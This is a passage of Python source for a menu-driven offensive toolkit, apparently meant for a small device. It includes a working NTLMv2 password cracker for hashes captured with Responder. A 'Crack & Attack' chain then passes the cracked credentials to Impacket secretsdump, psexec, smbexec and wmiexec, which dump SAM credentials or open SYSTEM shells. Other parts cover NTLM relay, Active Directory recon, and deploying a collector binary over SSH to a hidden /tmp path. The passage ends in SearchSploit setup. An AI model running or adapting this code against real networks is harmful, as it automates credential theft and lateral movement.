                # Pure-Python MD4 implementation
                def _f(x,y,z): return (x&y)|((~x)&z)
                def _g(x,y,z): return (x&y)|(x&z)|(y&z)
                def _h(x,y,z): return x^y^z
                def _lrot(x,n): return ((x<<n)|(x>>(32-n)))&0xffffffff
                msg = bytearray(data)
                orig_len = len(msg)
                msg.append(0x80)
                while len(msg) % 64 != 56: msg.append(0)
                msg += struct.pack('<Q', orig_len*8)
                a,b,c,d = 0x67452301,0xefcdab89,0x98badcfe,0x10325476
                for i in range(0,len(msg),64):
                    x = list(struct.unpack('<16I', bytes(msg[i:i+64])))
                    aa,bb,cc,dd = a,b,c,d
                    for j in [0,4,8,12]:
                        a=_lrot((a+_f(b,c,d)+x[j])&0xffffffff,3)
                        d=_lrot((d+_f(a,b,c)+x[j+1])&0xffffffff,7)
                        c=_lrot((c+_f(d,a,b)+x[j+2])&0xffffffff,11)
                        b=_lrot((b+_f(c,d,a)+x[j+3])&0xffffffff,19)
                    for j in [0,1,2,3]:
                        a=_lrot((a+_g(b,c,d)+x[j]+0x5a827999)&0xffffffff,3)
                        d=_lrot((d+_g(a,b,c)+x[j+4]+0x5a827999)&0xffffffff,5)
                        c=_lrot((c+_g(d,a,b)+x[j+8]+0x5a827999)&0xffffffff,9)
                        b=_lrot((b+_g(c,d,a)+x[j+12]+0x5a827999)&0xffffffff,13)
                    for j in [0,2,1,3]:
                        a=_lrot((a+_h(b,c,d)+x[j]+0x6ed9eba1)&0xffffffff,3)
                        d=_lrot((d+_h(a,b,c)+x[j+8]+0x6ed9eba1)&0xffffffff,9)
                        c=_lrot((c+_h(d,a,b)+x[j+4]+0x6ed9eba1)&0xffffffff,11)
                        b=_lrot((b+_h(c,d,a)+x[j+12]+0x6ed9eba1)&0xffffffff,15)
                    a=(a+aa)&0xffffffff; b=(b+bb)&0xffffffff
                    c=(c+cc)&0xffffffff; d=(d+dd)&0xffffffff
                return struct.pack('<4I',a,b,c,d)
            plog("blue", "[*] Python NTLMv2 cracker (no john needed)")
            with open(wordlist) as f:
                passwords = [l.strip() for l in f if l.strip()]
            plog("blue", f"    {len(passwords)} passwords to try against {len(hashes)} hashes\n")
            found = 0
            try:
                for hi, h in enumerate(hashes):
                    hl = h['hash_line'].strip()
                    # NTLMv2: user::domain:challenge:ntproof:rest_of_blob
                    # Split on :: first to separate user from rest
                    if '::' not in hl: continue
                    user_raw, rest = hl.split('::', 1)
                    rest_parts = rest.split(':')
                    # rest_parts: [domain, challenge, ntproof, blob...]
                    if len(rest_parts) < 4: continue
                    domain = rest_parts[0]
                    challenge = binascii.unhexlify(rest_parts[1])
                    ntproof = rest_parts[2].lower()
                    # Blob may contain colons if split wrong — rejoin
                    blob = binascii.unhexlify(''.join(rest_parts[3:]))
                    user_upper = user_raw.upper().encode('utf-16-le')
                    domain_enc = domain.encode('utf-16-le')
                    plog("cyan", f"  Hash {hi+1}/{len(hashes)}: {user_raw}")
                    for pi, pw in enumerate(passwords):
                        if pi % 50 == 0:
                            print(f"\r    Testing {pi}/{len(passwords)}...", end='', flush=True)
                        # NT hash of password
                        nt = _md4(pw.encode('utf-16-le'))
                        # NTLMv2 hash
                        ntv2 = hmac.new(nt, user_upper + domain_enc, 'md5').digest()
                        # NTProofStr
                        proof = hmac.new(ntv2, challenge + blob, 'md5').hexdigest()
                        if proof == ntproof:
                            print(f"\r    {'':40}", end='\r')
                            plog("green", f"  [CRACKED] {user_raw} : {pw}")
                            cache[user_raw] = pw
                            found += 1
                            break
                    else:
                        print(f"\r    {'':40}", end='\r')
                        plog("yellow", f"    Not cracked")
            except KeyboardInterrupt:
                plog("yellow", "\n[Stopped]")
            save_cracked(cache)
            plog("blue", f"\n[*] {found}/{len(hashes)} cracked")

        # Clean up hash file
        try: os.remove(hash_file)
        except: pass

        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()
        return load_cracked()

    def imp_crack_and_attack(stdscr):
        """Full chain: pick hash → crack → choose exploit → go."""
        cracked = load_cracked()
        if not cracked:
            # Try cracking first
            cracked = imp_quick_crack(stdscr)
        if not cracked:
            show_msg(stdscr, "No cracked creds available", 7)
            return
        # Pick a cracked user
        items = []
        for user, pw in cracked.items():
            items.append((f"{user} : {pw}", (user, pw)))
        sel = pick_list(stdscr, "Pick Cracked Creds", items)
        if not sel: return
        user, pw = sel
        # Find the matching hash to get domain + IP
        hashes = parse_responder_hashes()
        domain = ""
        target_ip = ""
        for h in hashes:
            hu = h.get('user','').lower()
            if hu == user.lower() or hu.split('\\')[-1] == user.lower():
                domain = h.get('domain', '') or ""
                target_ip = h.get('ip', '') or ""
                break
        if not target_ip:
            target_ip = get_input(stdscr, "Target IP")
        if not target_ip: return
        # Pick exploit
        if not check_install():
            show_msg(stdscr, "Impacket not installed!", 7)
            return
        # Use domain from hash, or "." for local
        disp_dom = domain if domain else "."
        exploit = pick_list(stdscr, f"Attack {disp_dom}\\{user}@{target_ip}", [
            ("SecretsDump (dump SAM/creds)", "secretsdump"),
            ("PsExec (SYSTEM shell)", "psexec"),
            ("SmbExec (stealth shell)", "smbexec"),
            ("WmiExec (WMI shell)", "wmiexec"),
        ])
        if not exploit: return
        # Impacket cred format: DOMAIN/user:pw or just ./user:pw for local
        cred_str = f"{disp_dom}/{user}:{pw}"
        tool_map = {
            "secretsdump": "secretsdump.py",
            "psexec": "psexec.py",
            "smbexec": "smbexec.py",
            "wmiexec": "wmiexec.py",
        }
        tool = find_tool(tool_map[exploit])
        if not tool: show_msg(stdscr, f"{tool_map[exploit]} not found!", 7); return
        cmd = f"python3 {tool} {cred_str}@{target_ip}"
        ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        curses.endwin()
        plog("red", f"\n  ╔═══════════════════════════════╗")
        plog("red", f"  ║   {exploit.upper().ljust(28)}║")
        plog("red", f"  ╚═══════════════════════════════╝")
        plog("blue", f"  Target : {target_ip}")
        plog("blue", f"  Creds  : {disp_dom}\\{user}:****")
        plog("yellow", f"\n[*] Launching {exploit}...\n")
        if exploit == "secretsdump":
            outfile = f"{LOOT_DIR}/impacket/{exploit}_{target_ip}_{ts}.txt"
            cmd += f" 2>&1 | tee {outfile}"
            try: subprocess.run(cmd, shell=True, timeout=120)
            except subprocess.TimeoutExpired: plog("yellow", "\n[!] Timed out")
            except KeyboardInterrupt: plog("yellow", "\n[Stopped]")
        else:
            try: pty.spawn(["bash", "-c", cmd])
            except KeyboardInterrupt: plog("yellow", "\n[Stopped]")
            except OSError: pass
        plog("green", "\n[+] Done")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    # ── Menu loop ──
    while True:
        installed = check_install()
        menu = []
        hash_count = len(parse_responder_hashes())
        cracked_count = len(load_cracked())
        menu.append((f"View Hashes ({hash_count} captured)", "hashes"))
        menu.append((f"Quick Crack ({cracked_count} cracked)", "crack"))
        if cracked_count > 0 and installed:
            menu.append((f"Crack & Attack ({cracked_count} ready)", "crack_attack"))
        if installed:
            menu += [
                ("SecretsDump (dump SAM/creds)", "secretsdump"),
                ("PsExec (SYSTEM shell)", "psexec"),
                ("SmbExec (stealth shell)", "smbexec"),
                ("WmiExec (WMI shell)", "wmiexec"),
                ("NTLM Relay (auto-relay)", "relay"),
            ]
        else:
            menu.append(("⚠ Install Impacket", "install"))
        action = pick_list(stdscr, "Impacket", menu)
        if not action: return
        if action == "install":
            curses.endwin()
            if install_impacket():
                show_msg(stdscr, "Impacket installed!", 6)
            else:
                plog("red", "[!] Install failed — try manually:")
                plog("blue", "    sudo pip install impacket --break-system-packages")
                print("\nPress any key...")
                wait_key()
                stdscr.refresh(); curses.doupdate()
        elif action == "hashes": imp_view_hashes(stdscr)
        elif action == "crack": imp_quick_crack(stdscr)
        elif action == "crack_attack": imp_crack_and_attack(stdscr)
        elif action == "secretsdump": imp_secretsdump(stdscr)
        elif action == "psexec": imp_exec(stdscr, "psexec")
        elif action == "smbexec": imp_exec(stdscr, "smbexec")
        elif action == "wmiexec": imp_exec(stdscr, "wmiexec")
        elif action == "relay": imp_relay(stdscr)

# ── BloodHound / GoLinHound / enum4linux-ng ────────────
GOLINHOUND_BIN = "/usr/local/bin/golinhound"
GOLINHOUND_URL = "https://github.com/RantaSec/golinhound/releases/latest/download/golinhound-linux-arm64"
ENUM4LINUX_DIR = "/opt/enum4linux-ng"

def bloodhound_menu(stdscr):
    """BloodHound AD recon, GoLinHound Linux/SSH, enum4linux-ng Windows workgroup."""

    def plog(color, msg):
        colors = {"red": "31", "green": "32", "blue": "34", "yellow": "33", "cyan": "36", "white": "37"}
        c = colors.get(color, "37")
        print(f"\033[1;{c}m{msg}\033[0m")
        sys.stdout.flush()

    def bh_installed():
        """Check if bloodhound-ce-python or bloodhound-python is on PATH."""
        for cmd in ["bloodhound-ce-python", "bloodhound-python"]:
            try:
                r = subprocess.run(f"which {cmd} 2>/dev/null", shell=True,
                                   capture_output=True, text=True, timeout=5)
                if r.returncode == 0 and r.stdout.strip():
                    return r.stdout.strip()
            except: pass
        return None

    def glh_installed():
        return os.path.isfile(GOLINHOUND_BIN) and os.access(GOLINHOUND_BIN, os.X_OK)

    def e4l_installed():
        """Check if enum4linux-ng is installed."""
        script = os.path.join(ENUM4LINUX_DIR, "enum4linux-ng.py")
        if os.path.isfile(script):
            return script
        # Check PATH too
        for cmd in ["enum4linux-ng", "enum4linux-ng.py"]:
            try:
                r = subprocess.run(f"which {cmd} 2>/dev/null", shell=True,
                                   capture_output=True, text=True, timeout=5)
                if r.returncode == 0 and r.stdout.strip():
                    return r.stdout.strip()
            except: pass
        return None

    def install_bloodhound(stdscr):
        curses.endwin()
        plog("yellow", "[*] Installing bloodhound-ce (Python)...")
        plog("blue", "[*] This may take a few minutes on Pi Zero")
        try:
            r = subprocess.run(
                "sudo pip install bloodhound-ce --break-system-packages 2>&1 | tail -10",
                shell=True, capture_output=True, text=True, timeout=600)
            print(r.stdout)
            if r.returncode != 0:
                plog("yellow", "[*] Trying legacy bloodhound package...")
                r = subprocess.run(
                    "sudo pip install bloodhound --break-system-packages 2>&1 | tail -10",
                    shell=True, capture_output=True, text=True, timeout=600)
                print(r.stdout)
            if bh_installed():
                plog("green", "[+] BloodHound Python installed!")
            else:
                plog("red", "[!] Install completed but binary not found")
                plog("blue", "    Try: sudo pip install bloodhound-ce --break-system-packages")
        except subprocess.TimeoutExpired:
            plog("red", "[!] Install timed out — Pi Zero is slow, try again")
        except Exception as e:
            plog("red", f"[!] Error: {e}")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    def install_golinhound(stdscr):
        curses.endwin()
        plog("yellow", "[*] Downloading GoLinHound (arm64)...")
        try:
            r = subprocess.run(
                f"sudo wget -q -O {GOLINHOUND_BIN} {GOLINHOUND_URL} && sudo chmod +x {GOLINHOUND_BIN}",
                shell=True, capture_output=True, text=True, timeout=120)
            if r.returncode == 0 and glh_installed():
                plog("green", "[+] GoLinHound installed!")
            else:
                plog("red", f"[!] Download failed: {r.stderr[:100]}")
        except subprocess.TimeoutExpired:
            plog("red", "[!] Download timed out")
        except Exception as e:
            plog("red", f"[!] Error: {e}")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    def install_enum4linux(stdscr):
        curses.endwin()
        plog("yellow", "[*] Installing enum4linux-ng...")
        try:
            if not os.path.isdir(ENUM4LINUX_DIR):
                r = subprocess.run(
                    ["sudo", "git", "clone", "https://github.com/cddmp/enum4linux-ng", ENUM4LINUX_DIR],
                    capture_output=True, text=True, timeout=120)
                if r.returncode != 0:
                    plog("red", f"[!] Clone failed: {r.stderr[:100]}")
                    print("\nPress any key..."); wait_key()
                    stdscr.refresh(); curses.doupdate(); return
            plog("blue", "[*] Installing Python deps...")
            r = subprocess.run(
                f"cd {ENUM4LINUX_DIR} && sudo pip install -r requirements.txt --break-system-packages 2>&1 | tail -5",
                shell=True, capture_output=True, text=True, timeout=300)
            print(r.stdout)
            # Also install smbclient if missing
            subprocess.run("sudo apt-get install -y smbclient 2>&1 | tail -3",
                          shell=True, capture_output=True, text=True, timeout=120)
            if e4l_installed():
                plog("green", "[+] enum4linux-ng installed!")
            else:
                plog("red", "[!] Install completed but script not found")
        except subprocess.TimeoutExpired:
            plog("red", "[!] Install timed out")
        except Exception as e:
            plog("red", f"[!] Error: {e}")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    def e4l_collect(stdscr):
        """Enumerate Windows/Samba host without AD."""
        e4l_bin = e4l_installed()
        if not e4l_bin:
            show_msg(stdscr, "enum4linux-ng not installed!", 7)
            return
        h, w = stdscr.getmaxyx()
        target = get_input(stdscr, "Target IP (single host):")
        if not target: return
        # Strip CIDR notation — enum4linux needs a single IP
        if "/" in target:
            target = target.split("/")[0]

        mode = pick_list(stdscr, "Scan Type", [
            ("All (-A) — full enum", "all"),
            ("Users + Groups", "ug"),
            ("Shares + Policies", "sp"),
            ("OS + Sessions", "os"),
            ("Custom flags...", "custom"),
        ])
        if not mode: return

        # Auth (optional for null sessions)
        auth = pick_list(stdscr, "Authentication", [
            ("Null Session (anonymous)", "null"),
            ("Username + Password", "cred"),
            ("NTLM Hash", "hash"),
        ])
        if auth is None: return

        cred = ""
        if auth == "cred":
            user = get_input(stdscr, "Username:")
            if not user: return
            pw = get_input(stdscr, "Password:")
            if not pw: return
            cred = f"-u '{user}' -p '{pw}'"
        elif auth == "hash":
            user = get_input(stdscr, "Username:")
            if not user: return
            ntlm = get_input(stdscr, "NTLM hash:")
            if not ntlm: return
            cred = f"-u '{user}' -H '{ntlm}'"

        flags = {
            "all": "-A",
            "ug": "-U -G -R",
            "sp": "-S -P",
            "os": "-O -L",
        }
        if mode == "custom":
            fl = get_input(stdscr, "Flags (eg -U -G -S):")
            if not fl: return
            scan_flags = fl
        else:
            scan_flags = flags[mode]

        outfile = loot_path("bloodhound", target)
        cmd = f"python3 {e4l_bin} {scan_flags} {cred} {target} -oJ {outfile.replace('.txt','.json')}"
        run_cmd(stdscr, cmd, cat="bloodhound", target=target, timeout_sec=300)

    def bh_collect(stdscr):
        """Collect AD data with bloodhound-python."""
        bh_bin = bh_installed()
        if not bh_bin:
            show_msg(stdscr, "BloodHound not installed!", 7)
            return
        h, w = stdscr.getmaxyx()
        domain = get_input(stdscr, "Domain (eg domain.local):")
        if not domain: return
        user = get_input(stdscr, "Username:")
        if not user: return

        auth = pick_list(stdscr, "Auth Method", [
            ("Password", "pass"),
            ("NTLM Hash", "hash"),
            ("Kerberos (ccache)", "kerb"),
        ])
        if not auth: return

        if auth == "pass":
            pw = get_input(stdscr, "Password:")
            if not pw: return
            cred = f"-u '{user}' -p '{pw}'"
        elif auth == "hash":
            ntlm = get_input(stdscr, "NTLM hash (LM:NT):")
            if not ntlm: return
            cred = f"-u '{user}' --hashes '{ntlm}'"
        else:
            cred = f"-u '{user}' -k"

        ns = get_input(stdscr, "DC/DNS IP (blank=auto):")
        ns_flag = f"-ns {ns}" if ns else ""

        collect = pick_list(stdscr, "Collection Method", [
            ("All (recommended)", "all"),
            ("Default (group/session/trust)", "default"),
            ("DCOnly (no host contact)", "dconly"),
            ("Custom...", "custom"),
        ])
        if not collect: return
        if collect == "custom":
            collect = get_input(stdscr, "Methods (eg Group,Session,ACL):")
            if not collect: return

        outdir = f"{LOOT_DIR}/bloodhound"
        bh_name = os.path.basename(bh_bin)
        cmd = f"cd {outdir} && {bh_bin} -d '{domain}' {cred} {ns_flag} -c {collect} --zip"
        run_cmd(stdscr, cmd, cat="bloodhound", target=domain, timeout_sec=600)

    def glh_collect(stdscr):
        """Collect Linux/SSH attack paths with GoLinHound."""
        if not glh_installed():
            show_msg(stdscr, "GoLinHound not installed!", 7)
            return
        outfile = loot_path("bloodhound", "golinhound")
        cmd = f"sudo {GOLINHOUND_BIN} collect"
        curses.endwin()
        plog("yellow", f"[*] Running GoLinHound local collection...")
        plog("blue", f"[Output → {outfile}]")
        plog("yellow", "[Ctrl+C to stop]\n")
        try:
            with open(outfile, "w") as f:
                r = subprocess.run(cmd, shell=True, stdout=f, stderr=subprocess.PIPE,
                                   text=True, timeout=300)
                if r.stderr.strip():
                    plog("yellow", f"[stderr] {r.stderr.strip()[:200]}")
            # Check output
            sz = os.path.getsize(outfile) if os.path.exists(outfile) else 0
            if sz > 10:
                plog("green", f"[+] Collection done — {sz} bytes → {outfile}")
                print("\nPress any key to view report...")
                wait_key()
                stdscr.refresh(); curses.doupdate()
                view_file(stdscr, outfile)
                return
            else:
                plog("red", "[!] No data collected (need sudo / nothing to map)")
                try: os.remove(outfile)
                except: pass
        except subprocess.TimeoutExpired:
            plog("red", "[!] Collection timed out")
        except KeyboardInterrupt:
            plog("yellow", "[Stopped]")
        except Exception as e:
            plog("red", f"[!] Error: {e}")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    def glh_remote(stdscr):
        """Deploy and run GoLinHound on remote Linux/Mac hosts via SSH."""
        GLH_BASE_URL = "https://github.com/RantaSec/golinhound/releases/latest/download"
        # Get target info
        target = get_input(stdscr, "Target IP:")
        if not target: return
        if "/" in target:
            target = target.split("/")[0]
        ssh_user = get_input(stdscr, "SSH Username:")
        if not ssh_user: return

        auth_items = [("Password", "pw"), ("SSH Key (default)", "key")]
        auth = pick_list(stdscr, "SSH Auth Method", auth_items)
        if not auth: return

        ssh_pass = ""
        ssh_cmd_prefix = ""
        scp_cmd_prefix = ""
        if auth == "pw":
            ssh_pass = get_input(stdscr, "SSH Password:")
            if not ssh_pass: return
            # Check sshpass available
            if shutil.which("sshpass"):
                ssh_cmd_prefix = f"sshpass -p '{ssh_pass}' ssh -o StrictHostKeyChecking=no"
                scp_cmd_prefix = f"sshpass -p '{ssh_pass}' scp -o StrictHostKeyChecking=no"
            else:
                show_msg(stdscr, "sshpass not found! Install: sudo apt install sshpass", 7)
                return
        else:
            ssh_cmd_prefix = "ssh -o StrictHostKeyChecking=no"
            scp_cmd_prefix = "scp -o StrictHostKeyChecking=no"

        curses.endwin()
        plog("yellow", f"[*] Remote GoLinHound — {ssh_user}@{target}")

        # Step 1: Detect remote OS and arch
        plog("blue", "[1/5] Detecting remote platform...")
        try:
            r = subprocess.run(
                f"{ssh_cmd_prefix} {ssh_user}@{target} 'uname -s && uname -m'",
                shell=True, capture_output=True, text=True, timeout=15)
            if r.returncode != 0:
                plog("red", f"[!] SSH failed: {r.stderr.strip()[:200]}")
                print("\nPress any key..."); wait_key()
                stdscr.refresh(); curses.doupdate(); return
            parts = r.stdout.strip().split("\n")
            if len(parts) < 2:
                plog("red", f"[!] Unexpected uname output: {r.stdout.strip()}")
                print("\nPress any key..."); wait_key()
                stdscr.refresh(); curses.doupdate(); return
            remote_os = parts[0].lower()    # linux or darwin
            remote_arch = parts[1].strip()  # x86_64, aarch64, arm64
        except subprocess.TimeoutExpired:
            plog("red", "[!] SSH connection timed out")
            print("\nPress any key..."); wait_key()
            stdscr.refresh(); curses.doupdate(); return

        # Map arch names
        arch_map = {"x86_64": "amd64", "aarch64": "arm64", "arm64": "arm64", "amd64": "amd64"}
        go_arch = arch_map.get(remote_arch, remote_arch)
        go_os = "darwin" if "darwin" in remote_os else "linux"
        bin_name = f"golinhound-{go_os}-{go_arch}"
        plog("green", f"    → {go_os}/{go_arch} ({remote_arch})")

        # Step 2: Check if we have the binary locally cached, or download
        cache_dir = f"{LOOT_DIR}/bloodhound/.glh_cache"
        os.makedirs(cache_dir, exist_ok=True)
        cached_bin = f"{cache_dir}/{bin_name}"

        if not os.path.isfile(cached_bin):
            plog("blue", f"[2/5] Downloading {bin_name}...")
            dl_url = f"{GLH_BASE_URL}/{bin_name}"
            dl = subprocess.run(
                f"wget -q -O '{cached_bin}' '{dl_url}'",
                shell=True, capture_output=True, text=True, timeout=60)
            if dl.returncode != 0 or not os.path.isfile(cached_bin) or os.path.getsize(cached_bin) < 1000:
                plog("red", f"[!] Download failed for {bin_name}")
                plog("yellow", f"    URL: {dl_url}")
                plog("yellow", f"    This arch may not have a prebuilt binary")
                try: os.remove(cached_bin)
                except: pass
                print("\nPress any key..."); wait_key()
                stdscr.refresh(); curses.doupdate(); return
            os.chmod(cached_bin, 0o755)
            plog("green", f"    → Cached {bin_name}")
        else:
            plog("green", f"[2/5] Using cached {bin_name}")

        # Step 3: SCP binary to target
        plog("blue", "[3/5] Deploying to target...")
        remote_path = "/tmp/.glh_collect"
        scp = subprocess.run(
            f"{scp_cmd_prefix} '{cached_bin}' {ssh_user}@{target}:{remote_path}",
            shell=True, capture_output=True, text=True, timeout=30)
        if scp.returncode != 0:
            plog("red", f"[!] SCP failed: {scp.stderr.strip()[:200]}")
            print("\nPress any key..."); wait_key()
            stdscr.refresh(); curses.doupdate(); return
        # Make executable on target
        subprocess.run(
            f"{ssh_cmd_prefix} {ssh_user}@{target} 'chmod +x {remote_path}'",
            shell=True, capture_output=True, timeout=10)

        # Step 4: Run GoLinHound remotely
        plog("blue", "[4/5] Running GoLinHound on target...")
        plog("yellow", "      (needs sudo on target)")
        try:
            r = subprocess.run(
                f"{ssh_cmd_prefix} {ssh_user}@{target} 'sudo {remote_path} collect 2>/dev/null'",
                shell=True, capture_output=True, text=True, timeout=300)
            json_out = r.stdout.strip()

            # Clean up remote binary
            subprocess.run(
                f"{ssh_cmd_prefix} {ssh_user}@{target} 'rm -f {remote_path}'",
                shell=True, capture_output=True, timeout=10)

            if not json_out or len(json_out) < 10:
                plog("red", "[!] No data collected (need sudo / nothing to map)")
                if r.stderr.strip():
                    plog("yellow", f"    stderr: {r.stderr.strip()[:200]}")
                print("\nPress any key..."); wait_key()
                stdscr.refresh(); curses.doupdate(); return

            # Step 5: Save output locally
            # Try to get hostname from the JSON
            hostname = target
            try:
                data = json.loads(json_out)
                for n in data.get("graph", {}).get("nodes", []):
                    if "SSHComputer" in str(n.get("kinds", [])):
                        hostname = n.get("properties", {}).get("FQDN", target)
                        break
            except: pass

            outfile = loot_path("bloodhound", f"glh_remote_{hostname}")
            with open(outfile, "w") as f:
                f.write(json_out)

            sz = len(json_out)
            plog("green", f"[5/5] Collected {sz} bytes from {hostname}")
            plog("green", f"      → {outfile}")

            print("\nPress any key to view report...")
            wait_key()
            stdscr.refresh(); curses.doupdate()
            view_file(stdscr, outfile)
            return

        except subprocess.TimeoutExpired:
            plog("red", "[!] Collection timed out (5 min)")
            subprocess.run(
                f"{ssh_cmd_prefix} {ssh_user}@{target} 'rm -f {remote_path}'",
                shell=True, capture_output=True, timeout=10)
        except KeyboardInterrupt:
            plog("yellow", "[Stopped]")
            subprocess.run(
                f"{ssh_cmd_prefix} {ssh_user}@{target} 'rm -f {remote_path}'",
                shell=True, capture_output=True, timeout=10)
        except Exception as e:
            plog("red", f"[!] Error: {e}")

        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    def glh_merge(stdscr):
        """Merge multiple GoLinHound JSON outputs."""
        if not glh_installed():
            show_msg(stdscr, "GoLinHound not installed!", 7)
            return
        bh_dir = f"{LOOT_DIR}/bloodhound"
        jsons = glob.glob(f"{bh_dir}/*golinhound*.txt") + glob.glob(f"{bh_dir}/*golinhound*.json")
        if len(jsons) < 2:
            show_msg(stdscr, "Need 2+ GoLinHound files to merge", 7)
            return
        outfile = loot_path("bloodhound", "glh_merged")
        cmd = f"cat {' '.join(jsons)} | {GOLINHOUND_BIN} merge"
        curses.endwin()
        plog("yellow", f"[*] Merging {len(jsons)} GoLinHound outputs...")
        try:
            with open(outfile, "w") as f:
                r = subprocess.run(cmd, shell=True, stdout=f, stderr=subprocess.PIPE,
                                   text=True, timeout=120)
            sz = os.path.getsize(outfile) if os.path.exists(outfile) else 0
            if sz > 10:
                plog("green", f"[+] Merged → {outfile} ({sz} bytes)")
            else:
                plog("red", "[!] Merge produced no output")
                try: os.remove(outfile)
                except: pass
        except Exception as e:
            plog("red", f"[!] Error: {e}")
        print("\nPress any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    def view_loot(stdscr):
        """Browse BloodHound loot directory."""
        bh_dir = f"{LOOT_DIR}/bloodhound"
        if not os.path.isdir(bh_dir):
            show_msg(stdscr, "No BloodHound loot yet", 7)
            return
        files = sorted(os.listdir(bh_dir), reverse=True)
        if not files:
            show_msg(stdscr, "No BloodHound loot files", 7)
            return
        items = []
        for f in files[:30]:
            fp = os.path.join(bh_dir, f)
            try: sz = os.path.getsize(fp)
            except: sz = 0
            label = f"{f} ({sz//1024}K)" if sz > 1024 else f"{f} ({sz}B)"
            items.append((label, fp))
        choice = pick_list(stdscr, "BloodHound Loot", items)
        if not choice: return
        if choice.endswith(".zip"):
            run_cmd_quick(stdscr, f"unzip -l '{choice}'")
        else:
            view_file(stdscr, choice)

    # ── Main loop ──
    while True:
        bh_ok = "✓" if bh_installed() else "✗"
        glh_ok = "✓" if glh_installed() else "✗"
        e4l_ok = "✓" if e4l_installed() else "✗"
        loot_count = len(glob.glob(f"{LOOT_DIR}/bloodhound/*")) if os.path.isdir(f"{LOOT_DIR}/bloodhound") else 0

        items = [
            ("─── Collect ───", None),
            (f"AD Recon (BloodHound) [{bh_ok}]", "bh_collect"),
            (f"Linux/SSH Local (GoLinHound) [{glh_ok}]", "glh_collect"),
            (f"Linux/SSH Remote (via SSH)", "glh_remote"),
            (f"Windows/SMB (enum4linux) [{e4l_ok}]", "e4l_collect"),
            (f"GoLinHound Merge", "glh_merge"),
            ("─── Loot ───", None),
            (f"View Loot ({loot_count} files)", "view_loot"),
            ("─── Install ───", None),
            (f"Install BloodHound.py [{bh_ok}]", "install_bh"),
            (f"Install GoLinHound [{glh_ok}]", "install_glh"),
            (f"Install enum4linux-ng [{e4l_ok}]", "install_e4l"),
        ]

        action = pick_list(stdscr, "Attack Path Mapping", items)
        if action is None: return
        if action == "bh_collect": bh_collect(stdscr)
        elif action == "glh_collect": glh_collect(stdscr)
        elif action == "glh_remote": glh_remote(stdscr)
        elif action == "e4l_collect": e4l_collect(stdscr)
        elif action == "glh_merge": glh_merge(stdscr)
        elif action == "view_loot": view_loot(stdscr)
        elif action == "install_bh": install_bloodhound(stdscr)
        elif action == "install_glh": install_golinhound(stdscr)
        elif action == "install_e4l": install_enum4linux(stdscr)

# ── SearchSploit (Exploit-DB CLI) ─────────────────────
def exploitdb_menu(stdscr):
    """SearchSploit — match nmap results to known exploits."""
    global HISTORY

    def ss_installed():
        try:
            r = subprocess.run("which searchsploit 2>/dev/null", shell=True,
                               capture_output=True, text=True, timeout=5)
            return r.returncode == 0 and r.stdout.strip()
        except: return False

    def install_ss(stdscr):
        curses.endwin()
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Installing SearchSploit from GitLab...")
        try:
            if not os.path.isdir("/opt/exploit-database"):
                print(f"\033[1;34m[*] Cloning exploit-database repo...\033[0m")
                subprocess.run("sudo git clone --depth 1 https://gitlab.com/exploit-database/exploitdb.git /opt/exploit-database 2>&1 | tail -5",
                               shell=True, timeout=300)
            # Install xmllint dependency
            subprocess.run("sudo apt-get install -y libxml2-utils 2>&1 | tail -3",
                           shell=True, timeout=60)
            # Symlink searchsploit into PATH
            if os.path.isfile("/opt/exploit-database/searchsploit"):
                subprocess.run("sudo ln -sf /opt/exploit-database/searchsploit /usr/local/bin/searchsploit",
                               shell=True, timeout=10)
            # Write correct .searchsploit_rc (needs full section definitions)
            rc_file = "/opt/exploit-database/.searchsploit_rc"
            rc_content = (
                '## Exploits\n'
                'files_array+=("files_exploits.csv")\n'
                'path_array+=("/opt/exploit-database")\n'
                'name_array+=("Exploit")\n'
                'package_array+=("exploitdb")\n'
                '## Shellcodes\n'
                'files_array+=("files_shellcodes.csv")\n'
                'path_array+=("/opt/exploit-database")\n'
                'name_array+=("Shellcode")\n'
                'package_array+=("exploitdb")\n'
            )
            try:
                subprocess.run(f"cat << 'RCEOF' | sudo tee {rc_file} >/dev/null\n{rc_content}RCEOF",
                               shell=True, timeout=10)
            except: pass
            # Also put a copy in home dir (searchsploit checks both)
            home_rc = os.path.expanduser("~/.searchsploit_rc")
            try:
                with open(home_rc, "w") as f:
                    f.write(rc_content)
            except: pass
            if ss_installed():
                print(f"\033[1;32m[+] searchsploit installed!\033[0m")
            else:
                print(f"\033[1;31m[!] Install failed\033[0m")
        except subprocess.TimeoutExpired:
            print(f"\033[1;31m[!] Timed out\033[0m")
        print(f"\n\033[1;31m[ZillaStrike]\033[0m Press any key...")
        wait_key()
        stdscr.refresh(); curses.doupdate()

    ss_ok = "✓" if ss_installed() else "✗"

    while True:
        action = pick_list(stdscr, "ExploitDB / SearchSploit", [
            ("Search by Keyword", "keyword"),
            ("Search by CVE", "cve"),
            ("Nmap Auto-Match", "nmap"),
            ("Update Database", "update"),
            (f"Install searchsploit [{ss_ok}]", "install"),
        ])
        if not action: return

        if action == "install":
            install_ss(stdscr)
            ss_ok = "✓" if ss_installed() else "✗"
            continue

        if not ss_installed():
            show_msg(stdscr, "searchsploit not installed!", 7)
            continue

        # Auto-install xmllint if missing (needed by searchsploit)
        try:
            r = subprocess.run("which xmllint 2>/dev/null", shell=True,
                               capture_output=True, text=True, timeout=5)
            if r.returncode != 0:
                subprocess.run("sudo apt-get install -y libxml2-utils 2>&1 >/dev/null",
                               shell=True, timeout=60)
        except: pass

        # Auto-fix .searchsploit_rc if it has wrong format (needs full sections)
        try:
            rc_file = "/opt/exploit-database/.searchsploit_rc"
            needs_fix = False
            if os.path.isfile(rc_file):
                with open(rc_file) as f:
                    rc = f.read()
                # Old format uses package_array[exploitdb]= or missing files_array
                if "package_array[" in rc or "files_array" not in rc:
                    needs_fix = True
            else:
                needs_fix = True
            if needs_fix:
                rc_fix = (
                    '## Exploits\n'
                    'files_array+=("files_exploits.csv")\n'
                    'path_array+=("/opt/exploit-database")\n'
